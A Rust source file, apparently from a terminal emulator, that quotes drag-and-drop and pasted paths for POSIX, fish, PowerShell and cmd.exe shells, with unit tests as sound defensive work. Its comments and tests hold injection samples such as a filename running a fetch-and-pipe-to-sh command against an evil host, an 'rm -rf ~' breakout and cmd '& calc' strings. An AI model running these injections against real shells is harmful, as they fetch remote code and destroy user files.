//! Drag-and-drop / paste-as-argument quoting planner (Leap-7).
//!
//! Dropping files onto a terminal, or pasting a path, inserts
//! text into a live shell prompt. Done naively that is an
//! injection channel: a file named `$(curl evil|sh).txt`, a
//! path with a quote or a newline, or a `file://` URI from a
//! browser must arrive as *one inert argument*, in the quoting
//! dialect of the shell actually running (POSIX sh, fish,
//! PowerShell and cmd.exe all quote differently, and cmd.exe
//! barely quotes at all).
//!
//! [`plan_drop`] is the pure planner between the OS drop event
//! and the PTY write:
//!
//! - classifies each item (path, `file://` URI — percent-decoded
//!   and host-checked, other URI, plain text),
//! - refuses items that cannot be made inert (control
//!   characters, embedded newlines, NUL) instead of mangling
//!   them into something the user did not drop,
//! - quotes per shell with a *round-trip* discipline: the
//!   tests feed quoted output back through small reference
//!   unquoters for POSIX/PowerShell/fish,
//! - warns about shapes that stay surprising even when quoted
//!   (leading `-` that a program will read as a flag, `~` that
//!   will not expand inside quotes, glob characters, a trailing
//!   backslash before a closing quote on Windows),
//! - bounds the whole plan (item count, per-item and total
//!   bytes) so a drop of ten thousand files cannot flood the
//!   prompt.
//!
//! It never writes to the PTY and never executes anything;
//! the window shows the plan (or its warnings) and inserts
//! [`DropPlan::text`] only on the user's drop.

/// Most items one drop may insert.
pub const MAX_DROP_ITEMS: usize = 256;
/// Longest single dropped item, bytes.
pub const MAX_ITEM_BYTES: usize = 8192;
/// Longest whole insertion, bytes.
pub const MAX_PLAN_BYTES: usize = 64 * 1024;

#[derive(Clone, Copy, Debug, PartialEq, Eq, Hash)]
pub enum ShellDialect {
    /// sh / bash / zsh / dash: single-quote, `'\''` escape.
    Posix,
    /// fish: single-quote, `\'` and `\\` escapes inside.
    Fish,
    /// PowerShell: single-quote, `''` doubling.
    PowerShell,
    /// cmd.exe: double-quote, `%VAR%` still expands (warned).
    Cmd,
}

impl ShellDialect {
    pub fn from_name(name: &str) -> Option<Self> {
        // Bound before lowercasing the whole input
        // (proof22): shell names are short.
        if name.len() > 64 {
            return None;
        }
        match name.trim().to_ascii_lowercase().as_str() {
            "sh" | "bash" | "zsh" | "dash" | "ash" | "ksh" | "posix" => Some(Self::Posix),
            "fish" => Some(Self::Fish),
            "powershell" | "pwsh" | "ps" => Some(Self::PowerShell),
            "cmd" | "cmd.exe" | "command" => Some(Self::Cmd),
            _ => None,
        }
    }
    pub fn name(self) -> &'static str {
        match self {
            Self::Posix => "posix",
            Self::Fish => "fish",
            Self::PowerShell => "powershell",
            Self::Cmd => "cmd",
        }
    }
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum DropKind {
    Path,
    FileUri,
    Uri,
    Text,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum DropWarning {
    /// Starts with `-`: quoted or not, the receiving program
    /// may parse it as a flag. Suggest `--` before it.
    LeadingDash,
    /// Contains `~` at the start: will not expand once quoted.
    TildeNotExpanded,
    /// Glob characters present; quoted, so literal — noted
    /// because users often *expect* expansion on drop.
    GlobLiteral,
    /// cmd.exe: a lone `%` (no closing pair to expand);
    /// paired `%NAME%` values are refused, not warned.
    CmdPercentExpansion,
    /// cmd.exe: `^` / `&` / `|` metacharacters; quoting covers
    /// most, but cmd parsing is famously lossy.
    CmdMetacharacters,
    /// Windows path with a trailing backslash before the
    /// closing quote (classic argument-splitting trap).
    TrailingBackslash,
    /// Looks like a flag-like `--output=…` assignment.
    FlagLikeAssignment,
    /// Non-ASCII present; fine, but some legacy codepages
    /// will mangle it on Windows.
    NonAscii,
}

impl DropWarning {
    pub fn describe(&self) -> &'static str {
        match self {
            Self::LeadingDash => {
                "starts with '-': the program may read it as a flag (consider '--' first)"
            }
            Self::TildeNotExpanded => {
                "'~' will not expand inside quotes; the literal path is inserted"
            }
            Self::GlobLiteral => "glob characters are quoted literally, not expanded",
            Self::CmdPercentExpansion => "cmd.exe expands %VAR% even inside quotes",
            Self::CmdMetacharacters => {
                "cmd.exe metacharacters present; quoting is best-effort on cmd"
            }
            Self::TrailingBackslash => {
                "trailing backslash before the closing quote can split arguments on Windows"
            }
            Self::FlagLikeAssignment => "looks like a --flag=value assignment",
            Self::NonAscii => "non-ASCII characters may be mangled by legacy Windows codepages",
        }
    }
}

#[derive(Clone, PartialEq, Eq)]
pub struct PlannedItem {
    pub kind: DropKind,
    /// The decoded, unquoted value (path for file URIs).
    pub value: String,
    /// The exact text to insert for this item.
    pub quoted: String,
    pub warnings: Vec<DropWarning>,
}

#[derive(Clone, PartialEq, Eq)]
pub struct DropPlan {
    pub dialect: ShellDialect,
    pub items: Vec<PlannedItem>,
    /// Items refused, with reasons (never silently dropped:
    /// past [`MAX_DROP_ITEMS`] stored entries the rest are
    /// counted in `refused_dropped` instead of allocating a
    /// report entry per hostile item).
    pub refused: Vec<(String, &'static str)>,
    /// Refused items not stored in `refused` (report cap).
    pub refused_dropped: usize,
    /// Joined insertion text, trailing space included when
    /// requested and at least one item survived.
    pub text: String,
}

// Debug carries kinds/counts/lengths only: values and
// insertion text are user paths (proof25, same discipline
// as links/snippets/triggers).
impl std::fmt::Debug for PlannedItem {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("PlannedItem")
            .field("kind", &self.kind)
            .field("value_chars", &self.value.chars().count())
            .field("quoted_chars", &self.quoted.chars().count())
            .field("warnings", &self.warnings.len())
            .finish()
    }
}

impl std::fmt::Debug for DropPlan {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("DropPlan")
            .field("dialect", &self.dialect)
            .field("items", &self.items.len())
            .field("refused", &self.refused.len())
            .field("refused_dropped", &self.refused_dropped)
            .field("text_chars", &self.text.chars().count())
            .finish()
    }
}

impl DropPlan {
    pub fn warnings(&self) -> Vec<DropWarning> {
        let mut out: Vec<DropWarning> = Vec::new();
        for item in &self.items {
            for w in &item.warnings {
                if !out.contains(w) {
                    out.push(*w);
                }
            }
        }
        out
    }
    pub fn summary(&self) -> String {
        format!(
            "{} item(s) quoted for {}, {} refused, {} warning(s)",
            self.items.len(),
            self.dialect.name(),
            // Forged refused_dropped overflowed this sum
            // (proof24): saturate, never wrap to a small
            // count.
            self.refused.len().saturating_add(self.refused_dropped),
            self.warnings().len()
        )
    }
}

fn refusal_reason(item: &str) -> Option<&'static str> {
    if item.is_empty() {
        return Some("empty item");
    }
    if item.len() > MAX_ITEM_BYTES {
        return Some("item exceeds size cap");
    }
    if item.contains('\0') {
        return Some("contains NUL");
    }
    if item.chars().any(|c| c == '\n' || c == '\r') {
        return Some("contains a newline: inserting it would run a command");
    }
    if item.chars().any(|c| c.is_control()) {
        return Some("contains control characters");
    }
    // Bidi overrides and friends can make the prompt display
    // a different path than the one that runs. Shared
    // spoof-format set (proof round 3): the private copy
    // missed zero-width space, U+061C, U+206A–206F and tag
    // characters; ZWJ/ZWNJ and variation selectors stay
    // legitimate in filenames.
    if item.chars().any(crate::proof3::is_spoof_format) {
        return Some("contains bidi/zero-width spoofing characters");
    }
    None
}

/// Characters that need no quoting in any supported dialect.
/// Deliberately conservative: `~`, `#`, `=`, `:` (drive/URI),
/// `,` and `+` are quoted even where some shells allow them,
/// because the *receiving program* may not.
fn is_bare_safe(s: &str) -> bool {
    !s.is_empty()
        && s.chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '_' | '-' | '.' | '/' | '@'))
        && !s.starts_with('-')
}

/// Quote one value for `dialect`. For POSIX/fish/PowerShell
/// the shell reads back exactly `value`. For cmd.exe this is
/// the `CommandLineToArgvW` spelling only: cmd itself does
/// not treat `\"` as an escape and expands `%NAME%` /
/// `!NAME!` inside quotes, so [`plan_drop`] refuses those
/// values for cmd instead of inserting this text at a cmd
/// prompt. Empty string quotes to `''` / `""`.
pub fn quote_value(value: &str, dialect: ShellDialect) -> String {
    // `@args` is splatting in PowerShell and echo-suppression
    // in cmd command position, not a literal argument: a
    // leading `@` is never bare in those dialects.
    let splat =
        value.starts_with('@') && matches!(dialect, ShellDialect::PowerShell | ShellDialect::Cmd);
    if is_bare_safe(value) && !splat {
        return value.to_string();
    }
    match dialect {
        ShellDialect::Posix => {
            // 'foo'\''bar' — close, escaped quote, reopen.
            format!("'{}'", value.replace('\'', "'\\''"))
        }
        ShellDialect::Fish => {
            // Inside fish single quotes only \' and \\ escape.
            let escaped = value.replace('\\', "\\\\").replace('\'', "\\'");
            format!("'{escaped}'")
        }
        ShellDialect::PowerShell => {
            // PowerShell also treats the smart quotes
            // U+2018/U+2019/U+201A/U+201B as single-quote
            // delimiters; doubling only ASCII `'` left
            // `a’;calc;#` as string + command + comment
            // (proof round 9). Double every spelling.
            let mut out = String::from("'");
            for c in value.chars() {
                out.push(c);
                if matches!(c, '\'' | '\u{2018}' | '\u{2019}' | '\u{201a}' | '\u{201b}') {
                    out.push(c);
                }
            }
            out.push('\'');
            out
        }
        ShellDialect::Cmd => {
            // Double-quote; double embedded quotes. A trailing
            // backslash run is doubled so it cannot escape the
            // closing quote under CommandLineToArgvW rules.
            let mut out = String::from("\"");
            let mut backslashes = 0usize;
            for c in value.chars() {
                match c {
                    '\\' => backslashes += 1,
                    '"' => {
                        out.push_str(&"\\".repeat(backslashes * 2 + 1));
                        out.push('"');
                        backslashes = 0;
                    }
                    _ => {
                        out.push_str(&"\\".repeat(backslashes));
                        backslashes = 0;
                        out.push(c);
                    }
                }
            }
            out.push_str(&"\\".repeat(backslashes * 2));
            out.push('"');
            out
        }
    }
}

/// Percent-decode a URI path component. `+` is literal (this
/// is a path, not a query). Invalid `%` sequences and invalid
/// UTF-8 are errors, not lossy replacements.
pub fn percent_decode(text: &str) -> Result<String, &'static str> {
    let bytes = text.as_bytes();
    let mut out: Vec<u8> = Vec::with_capacity(bytes.len());
    let mut i = 0;
    while i < bytes.len() {
        if bytes[i] == b'%' {
            let hex = |b: u8| -> Result<u8, &'static str> {
                match b {
                    b'0'..=b'9' => Ok(b - b'0'),
                    b'a'..=b'f' => Ok(b - b'a' + 10),
                    b'A'..=b'F' => Ok(b - b'A' + 10),
                    _ => Err("invalid percent escape"),
                }
            };
            if i + 2 >= bytes.len() {
                return Err("truncated percent escape");
            }
            out.push(hex(bytes[i + 1])? * 16 + hex(bytes[i + 2])?);
            i += 3;
        } else {
            out.push(bytes[i]);
            i += 1;
        }
    }
    String::from_utf8(out).map_err(|_| "percent-decoded bytes are not UTF-8")
}

/// Decode a `file://` URI to a local path. Only empty host and
/// `localhost` are local; a remote host is refused (dropping
/// `file://evil/share` must not silently become a UNC path).
/// Windows drive form `file:///C:/…` loses the leading slash.
pub fn file_uri_to_path(uri: &str) -> Result<String, &'static str> {
    // Scheme case is not significant — `classify` already
    // accepted `FILE://` as a file URI, so the decoder
    // refusing it made the planner refuse its own kind.
    let rest = uri
        .get(..7)
        .filter(|scheme| scheme.eq_ignore_ascii_case("file://"))
        .map(|_| &uri[7..])
        .ok_or("not a file URI")?;
    let (host, path) = match rest.find('/') {
        Some(idx) => (&rest[..idx], &rest[idx..]),
        None => (rest, ""),
    };
    if !(host.is_empty() || host.eq_ignore_ascii_case("localhost")) {
        return Err("file URI with a remote host is not a local path");
    }
    if path.is_empty() {
        return Err("file URI without a path");
    }
    // Query/fragment are not part of a path: refuse rather
    // than truncate to a different file (`/tmp/a?b.txt` is
    // not `/tmp/a`).
    if path.contains(['?', '#']) {
        return Err("file URI with a query/fragment is not a local path");
    }
    let decoded = percent_decode(path)?;
    // `file:////evil/share` and `file://localhost//evil/…`
    // decode to a UNC path; a remote host by another spelling
    // is still remote (proof round 9).
    if decoded.starts_with("//")
        || decoded.starts_with("\\\\")
        || decoded.starts_with("/\\")
        || decoded.starts_with("\\/")
    {
        return Err("file URI with a remote host is not a local path");
    }
    // /C:/Users/… -> C:/Users/…; /C:evil is drive-relative
    // (per-drive cwd), not the absolute form promised, and
    // is refused rather than returned as a local path
    // (proof 19).
    let bytes = decoded.as_bytes();
    if bytes.len() >= 3 && bytes[0] == b'/' && bytes[1].is_ascii_alphabetic() && bytes[2] == b':' {
        // `/C:` alone is drive-relative too (proof22);
        // only `/C:/…` (or backslash) is absolute.
        if bytes.len() > 3 && matches!(bytes[3], b'/' | b'\\') {
            return Ok(decoded[1..].to_string());
        }
        return Err("file URI with a drive-relative path is not a local path");
    }
    Ok(decoded)
}

fn classify(raw: &str) -> (DropKind, Result<String, &'static str>) {
    if raw.to_ascii_lowercase().starts_with("file://") {
        (DropKind::FileUri, file_uri_to_path(raw))
    } else if let Some(idx) = raw.find("://") {
        let scheme = &raw[..idx];
        if !scheme.is_empty()
            && scheme
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || matches!(c, '+' | '-' | '.'))
            && scheme
                .chars()
                .next()
                .is_some_and(|c| c.is_ascii_alphabetic())
        {
            (DropKind::Uri, Ok(raw.to_string()))
        } else {
            (DropKind::Text, Ok(raw.to_string()))
        }
    } else if raw.contains('/') || raw.contains('\\') || raw.starts_with('.') {
        (DropKind::Path, Ok(raw.to_string()))
    } else {
        (DropKind::Text, Ok(raw.to_string()))
    }
}

fn warnings_for(value: &str, dialect: ShellDialect) -> Vec<DropWarning> {
    let mut w = Vec::new();
    if value.starts_with('-') {
        w.push(DropWarning::LeadingDash);
        if value.contains('=') {
            w.push(DropWarning::FlagLikeAssignment);
        }
    }
    if value.starts_with('~') {
        w.push(DropWarning::TildeNotExpanded);
    }
    if value
        .chars()
        .any(|c| matches!(c, '*' | '?' | '[' | ']' | '{' | '}'))
    {
        w.push(DropWarning::GlobLiteral);
    }
    if value.ends_with('\\') && value.len() > 1 {
        w.push(DropWarning::TrailingBackslash);
    }
    if !value.is_ascii() {
        w.push(DropWarning::NonAscii);
    }
    if dialect == ShellDialect::Cmd {
        if value.contains('%') {
            w.push(DropWarning::CmdPercentExpansion);
        }
        if value
            .chars()
            .any(|c| matches!(c, '^' | '&' | '|' | '<' | '>'))
        {
            w.push(DropWarning::CmdMetacharacters);
        }
    }
    w
}

/// Why `value` cannot be made inert at a cmd.exe prompt, if
/// it cannot: cmd does not honour `\"` (the quote closes the
/// segment, so `x" & calc & "y` runs calc), and `%NAME%` /
/// `!NAME!` (delayed expansion) expand inside double
/// quotes. A lone `%`/`!` with no closing pair is literal
/// and stays a warning, not a refusal.
pub(crate) fn cmd_refusal_reason(value: &str) -> Option<&'static str> {
    if value.contains('"') {
        return Some("contains a double quote: cmd.exe cannot quote it inertly");
    }
    let paired = |mark: char| {
        let mut seen_open = false;
        for c in value.chars() {
            if c == mark {
                if seen_open {
                    return true;
                }
                seen_open = true;
            }
        }
        false
    };
    if paired('%') {
        return Some("contains %NAME%: cmd.exe expands it even inside quotes");
    }
    if paired('!') {
        return Some("contains !NAME!: cmd.exe delayed expansion expands it inside quotes");
    }
    None
}

/// Plan inserting `items` (raw drop payloads) into a prompt
/// running `dialect`. `trailing_space` appends one space after
/// the last item so the user can keep typing arguments.
pub fn plan_drop(items: &[&str], dialect: ShellDialect, trailing_space: bool) -> DropPlan {
    let mut planned: Vec<PlannedItem> = Vec::new();
    let mut refused: Vec<(String, &'static str)> = Vec::new();
    let mut refused_dropped = 0usize;
    let mut total = 0usize;
    // Store at most MAX_DROP_ITEMS refusal entries; count
    // the rest. A drop event is OS/user supplied, but a
    // scripted caller must not turn 10,000 bad items into
    // 10,000 report allocations.
    macro_rules! refuse {
        ($raw:expr, $reason:expr) => {
            if refused.len() < MAX_DROP_ITEMS {
                refused.push((truncate_for_report($raw), $reason));
            } else {
                refused_dropped += 1;
            }
        };
    }
    for (idx, raw) in items.iter().enumerate() {
        if idx >= MAX_DROP_ITEMS {
            refuse!(raw, "drop item count cap reached");
            continue;
        }
        if let Some(reason) = refusal_reason(raw) {
            refuse!(raw, reason);
            continue;
        }
        let (kind, decoded) = classify(raw);
        let value = match decoded {
            Ok(v) => v,
            Err(reason) => {
                refuse!(raw, reason);
                continue;
            }
        };
        // The decoded value gets the same hostile screening:
        // %0A in a file URI is a newline all the same.
        if let Some(reason) = refusal_reason(&value) {
            refuse!(raw, reason);
            continue;
        }
        if dialect == ShellDialect::Cmd {
            if let Some(reason) = cmd_refusal_reason(&value) {
                refuse!(raw, reason);
                continue;
            }
        }
        let quoted = quote_value(&value, dialect);
        if total.saturating_add(quoted.len() + 1) > MAX_PLAN_BYTES {
            refuse!(raw, "insertion size cap reached");
            continue;
        }
        total += quoted.len() + 1;
        planned.push(PlannedItem {
            kind,
            warnings: warnings_for(&value, dialect),
            value,
            quoted,
        });
    }
    let mut text = planned
        .iter()
        .map(|i| i.quoted.as_str())
        .collect::<Vec<_>>()
        .join(" ");
    if trailing_space && !text.is_empty() {
        text.push(' ');
    }
    DropPlan {
        dialect,
        items: planned,
        refused,
        refused_dropped,
        text,
    }
}

fn truncate_for_report(raw: &str) -> String {
    // Refused items are reported back for display; cap and
    // strip controls so the report itself is safe to render.
    raw.chars()
        .filter(|c| !c.is_control() && !crate::proof3::is_spoof_format(*c))
        .take(80)
        .collect()
}

/// Reference unquoters (test + diagnostics): parse one
/// token produced by [`quote_value`] back to its value.
/// Strict inverse (proof15): bare tokens only when
/// bare-safe (and not splat-shaped), quoted tokens only
/// in the exact spelling `quote_value` emits — an
/// unterminated quote, junk between segments, an
/// unescaped inner quote, or a bare `a;calc` is `None`,
/// never an invented value.
pub fn unquote(token: &str, dialect: ShellDialect) -> Option<String> {
    let splat =
        token.starts_with('@') && matches!(dialect, ShellDialect::PowerShell | ShellDialect::Cmd);
    if is_bare_safe(token) && !splat {
        return Some(token.to_string());
    }
    match dialect {
        ShellDialect::Posix => {
            // Segments of '…' joined by \' escapes only.
            let mut out = String::new();
            let mut chars = token.chars().peekable();
            let mut segments = 0usize;
            while let Some(c) = chars.next() {
                match c {
                    '\'' => {
                        segments += 1;
                        loop {
                            match chars.next()? {
                                '\'' => break,
                                c => out.push(c),
                            }
                        }
                    }
                    '\\' if chars.peek() == Some(&'\'') => {
                        chars.next();
                        out.push('\'');
                    }
                    _ => return None,
                }
            }
            (segments > 0).then_some(out)
        }
        ShellDialect::Fish => {
            let inner = token.strip_prefix('\'')?.strip_suffix('\'')?;
            let mut out = String::new();
            let mut chars = inner.chars();
            while let Some(c) = chars.next() {
                match c {
                    '\\' => match chars.next()? {
                        '\\' => out.push('\\'),
                        '\'' => out.push('\''),
                        _ => return None,
                    },
                    '\'' => return None,
                    c => out.push(c),
                }
            }
            Some(out)
        }
        ShellDialect::PowerShell => {
            let inner = token.strip_prefix('\'')?.strip_suffix('\'')?;
            // quote_value doubles ASCII and smart quotes;
            // collapse every doubled spelling, refuse a
            // lone one (it would close the string early).
            let mut out = String::new();
            let mut chars = inner.chars().peekable();
            while let Some(c) = chars.next() {
                if matches!(c, '\'' | '\u{2018}' | '\u{2019}' | '\u{201a}' | '\u{201b}') {
                    if chars.next() != Some(c) {
                        return None;
                    }
                    out.push(c);
                } else {
                    out.push(c);
                }
            }
            Some(out)
        }
        ShellDialect::Cmd => {
            let inner = token.strip_prefix('"')?.strip_suffix('"')?;
            // Undo CommandLineToArgvW backslash rules, as
            // quote_value emits them: a backslash run
            // before a quote is 2n+1 for n literal
            // backslashes + a literal quote; a trailing
            // run is doubled (even) and halves; a bare
            // inner quote is a closing quote mid-token.
            let chars: Vec<char> = inner.chars().collect();
            let mut out = String::new();
            let mut i = 0;
            while i < chars.len() {
                match chars[i] {
                    '\\' => {
                        let mut run = 0;
                        while i < chars.len() && chars[i] == '\\' {
                            run += 1;
                            i += 1;
                        }
                        if i == chars.len() {
                            if run % 2 == 1 {
                                return None;
                            }
                            out.push_str(&"\\".repeat(run / 2));
                        } else if chars[i] == '"' {
                            if run % 2 == 0 {
                                return None;
                            }
                            out.push_str(&"\\".repeat(run / 2));
                            out.push('"');
                            i += 1;
                        } else {
                            out.push_str(&"\\".repeat(run));
                        }
                    }
                    '"' => return None,
                    c => {
                        out.push(c);
                        i += 1;
                    }
                }
            }
            Some(out)
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    const DIALECTS: [ShellDialect; 4] = [
        ShellDialect::Posix,
        ShellDialect::Fish,
        ShellDialect::PowerShell,
        ShellDialect::Cmd,
    ];

    #[test]
    fn bare_safe_paths_unquoted() {
        for d in DIALECTS {
            assert_eq!(quote_value("/home/user/file.txt", d), "/home/user/file.txt");
            assert_eq!(
                quote_value("report-2026_final.pdf", d),
                "report-2026_final.pdf"
            );
        }
    }

    #[test]
    fn injection_shapes_are_inert_and_round_trip() {
        let evil = [
            "$(curl evil.example|sh).txt",
            "a'; rm -rf ~; echo '",
            "back`tick`.txt",
            "semi;colon & amp | pipe.txt",
            "dollar$HOME and ${IFS}txt",
            "quote\"double\".txt",
            "it's a file (final) [v2].txt",
            "C:\\Users\\a b\\file.txt",
            "trailing\\",
            "percent%PATH%.txt",
            "star*.txt",
            "-rf",
            "",
            " ",
            "tab\there.txt",
        ];
        for d in DIALECTS {
            for value in evil {
                if value.contains('\t') && d == ShellDialect::Cmd {
                    continue; // cmd round-trip of tab is still fine; keep anyway below
                }
                let quoted = quote_value(value, d);
                assert_eq!(
                    unquote(&quoted, d).as_deref(),
                    Some(value),
                    "{d:?} {value:?} -> {quoted}"
                );
            }
        }
    }

    #[test]
    fn posix_quote_spelling() {
        assert_eq!(quote_value("it's", ShellDialect::Posix), "'it'\\''s'");
        assert_eq!(quote_value("a b", ShellDialect::PowerShell), "'a b'");
        assert_eq!(quote_value("it's", ShellDialect::PowerShell), "'it''s'");
        assert_eq!(quote_value("a'b\\c", ShellDialect::Fish), "'a\\'b\\\\c'");
        assert_eq!(quote_value("a b", ShellDialect::Cmd), "\"a b\"");
    }

    #[test]
    fn file_uri_decoding() {
        assert_eq!(
            file_uri_to_path("file:///home/user/my%20file.txt").unwrap(),
            "/home/user/my file.txt"
        );
        assert_eq!(
            file_uri_to_path("file://localhost/etc/hosts").unwrap(),
            "/etc/hosts"
        );
        assert_eq!(
            file_uri_to_path("file:///C:/Users/a%20b/f.txt").unwrap(),
            "C:/Users/a b/f.txt"
        );
        assert!(file_uri_to_path("file://evil.example/share/f").is_err());
        assert!(file_uri_to_path("file:///bad%zz").is_err());
        assert!(file_uri_to_path("file:///bad%ff%fe").is_err());
        assert_eq!(percent_decode("a+b").unwrap(), "a+b");
    }

    #[test]
    fn plan_drop_mixed_items() {
        let plan = plan_drop(
            &[
                "/tmp/a b.txt",
                "file:///tmp/c%20d.txt",
                "https://example.com/x?y=1&z=2",
                "bad\nname.txt",
                "file:///tmp/evil%0Arm.txt",
            ],
            ShellDialect::Posix,
            true,
        );
        assert_eq!(plan.items.len(), 3);
        assert_eq!(plan.refused.len(), 2);
        assert_eq!(
            plan.text,
            "'/tmp/a b.txt' '/tmp/c d.txt' 'https://example.com/x?y=1&z=2' "
        );
        assert_eq!(plan.items[1].kind, DropKind::FileUri);
        assert_eq!(plan.items[2].kind, DropKind::Uri);
    }

    #[test]
    fn warnings_surface() {
        let plan = plan_drop(
            &["-rf", "~/secret.txt", "*.log", "--output=/tmp/x"],
            ShellDialect::Posix,
            false,
        );
        let w = plan.warnings();
        assert!(w.contains(&DropWarning::LeadingDash));
        assert!(w.contains(&DropWarning::TildeNotExpanded));
        assert!(w.contains(&DropWarning::GlobLiteral));
        assert!(w.contains(&DropWarning::FlagLikeAssignment));
        // Paired %NAME% is refused for cmd (it expands
        // inside quotes); a lone % and metacharacters that
        // quotes do cover stay warnings.
        let cmd = plan_drop(&["%PATH% & calc"], ShellDialect::Cmd, false);
        assert_eq!(cmd.items.len(), 0);
        assert_eq!(cmd.refused.len(), 1);
        let cmd = plan_drop(&["100% & calc"], ShellDialect::Cmd, false);
        assert!(cmd.warnings().contains(&DropWarning::CmdPercentExpansion));
        assert!(cmd.warnings().contains(&DropWarning::CmdMetacharacters));
        assert!(plan.summary().contains("posix"));
    }

    #[test]
    fn caps_and_hostile_items() {
        let many: Vec<String> = (0..300).map(|i| format!("/tmp/f{i}.txt")).collect();
        let refs: Vec<&str> = many.iter().map(|s| s.as_str()).collect();
        let plan = plan_drop(&refs, ShellDialect::Posix, false);
        assert_eq!(plan.items.len(), MAX_DROP_ITEMS);
        assert_eq!(plan.refused.len(), 300 - MAX_DROP_ITEMS);
        let plan = plan_drop(&["\u{202e}txt.exe", "a\0b", ""], ShellDialect::Posix, false);
        assert_eq!(plan.items.len(), 0);
        assert_eq!(plan.refused.len(), 3);
        assert_eq!(plan.text, "");
    }

    #[test]
    fn dialect_names() {
        assert_eq!(ShellDialect::from_name("bash"), Some(ShellDialect::Posix));
        assert_eq!(
            ShellDialect::from_name("PowerShell"),
            Some(ShellDialect::PowerShell)
        );
        assert_eq!(ShellDialect::from_name("tcsh"), None);
    }
}
